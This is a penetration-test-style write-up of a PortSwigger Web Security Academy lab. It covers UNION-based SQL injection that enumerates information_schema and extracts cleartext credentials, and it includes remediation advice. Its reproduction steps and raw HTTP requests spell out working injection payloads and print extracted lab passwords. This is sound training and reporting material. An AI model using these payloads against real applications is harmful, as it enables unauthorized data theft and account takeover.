# SQLI-005: SQL injection — listing database contents on non-Oracle databases

**Author:** Badal Singh
**Date:** 19/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** SQL injection attack, listing the database contents on non-Oracle databases

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-005 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, four sequential UNION-based requests, no filtering observed |
| CVSS 3.1 | 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Affected asset | `GET /filter?category=` on the shop application |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `category` parameter is vulnerable to SQL injection and supports UNION-based attacks (established in SQLI-004). Because the application does not restrict which tables can be queried, an attacker can use the same injection point to read the database's own schema metadata (`information_schema`) and then pivot to reading arbitrary application tables, including credential storage.

## Steps to reproduce

1. Column count and string-column position were established as in SQLI-004 (`ORDER BY`, two columns).
2. Enumerate user-created tables:
   `/filter?category=Pets'+UNION+SELECT+table_name,NULL+FROM+INFORMATION_SCHEMA.TABLES--+-`
   The response lists table names available to the database account, including an application table named `users_mvzuot`. See Figure 1.
3. Enumerate the columns of that table:
   `/filter?category=Pets'+UNION+SELECT+column_name,NULL+FROM+INFORMATION_SCHEMA.COLUMNS+WHERE+table_name='users_mvzuot'--+-`
   The response lists the column names `username_lyvdew` and `password_kcnxls`. See Figure 2.
4. Extract the data directly:
   `/filter?category=Pets'+UNION+SELECT+username_lyvdew,password_kcnxls+FROM+users_mvzuot--+-`
   The response renders the stored credential pairs in cleartext, including the account `wiener` with password `6kdgoxn3174z5utq143f`, and the `administrator` account with password `tf83z6xv5cx44ctrluyc`. See Figure 3.

## Impact

An unauthenticated attacker can enumerate the full database schema and extract arbitrary table contents, including a complete set of application usernames and passwords. Because the extracted credentials included the `administrator` account, this finding results in full account takeover of the highest-privilege user, with downstream impact equivalent to the authentication bypass in SQLI-002 but reached through data exfiltration rather than a logic flaw. The risk is rated High on that basis.

A secondary issue was observed during extraction: passwords are stored in cleartext rather than hashed. Even if the SQL injection point is fixed, cleartext password storage means any other means of database access (backup exposure, insider access, a different vulnerability) immediately yields usable plaintext credentials rather than hashes that would still require cracking. This is reported as a secondary finding, since it compounds the severity of SQLI-005 and would need independent remediation.

## Evidence

![Figure 1: UNION query against INFORMATION_SCHEMA.TABLES, request and rendered response (session cookie redacted)](evidence/sqli-lab5-tables.png)

*Figure 1: Request enumerating table names via `INFORMATION_SCHEMA.TABLES`. The application table `users_mvzuot` appears further down the same response, among the schema's default tables. Session cookie redacted.*

![Figure 2: UNION query against INFORMATION_SCHEMA.COLUMNS, request and rendered response (session cookie redacted)](evidence/sqli-lab5-columns.png)

*Figure 2: Request enumerating columns. The sensitive columns `username_lyvdew` and `password_kcnxls` appear further down the same response, among the schema's default columns. Session cookie redacted.*

![Figure 3: Final extraction query reading username_lyvdew and password_kcnxls from users_mvzuot, with the result showing cleartext credentials (session cookie redacted)](evidence/sqli-lab5-extraction.png)

*Figure 3: Final payload `SELECT username_lyvdew,password_kcnxls FROM users_mvzuot`, returning cleartext credentials, including the account `wiener`. Session cookie redacted.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot be used to query arbitrary tables or schema metadata.
- **Defense in depth:**
  - Apply least-privilege database accounts: the application's database user should not have read access to `information_schema` or to any table it does not need at runtime.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext, so that even a successful data read does not yield directly usable credentials.
  - Enforce password rotation and forced re-authentication for all accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw requests

Session cookie redacted in all three.

```http
GET /filter?category=Pets'+UNION+SELECT+table_name,NULL+FROM+INFORMATION_SCHEMA.TABLES--+- HTTP/2
Host: 0ad20047032f325181c634b10091000a.web-security-academy.net
Cookie: session=[REDACTED]
```

```http
GET /filter?category=Pets'+UNION+SELECT+column_name,NULL+FROM+INFORMATION_SCHEMA.COLUMNS+WHERE+table_name='users_mvzuot'--+- HTTP/2
Host: 0ad20047032f325181c634b10091000a.web-security-academy.net
Cookie: session=[REDACTED]
```

```http
GET /filter?category=Pets'+UNION+SELECT+username_lyvdew,password_kcnxls+FROM+users_mvzuot--+- HTTP/2
Host: 0ad20047032f325181c634b10091000a.web-security-academy.net
Cookie: session=[REDACTED]
```
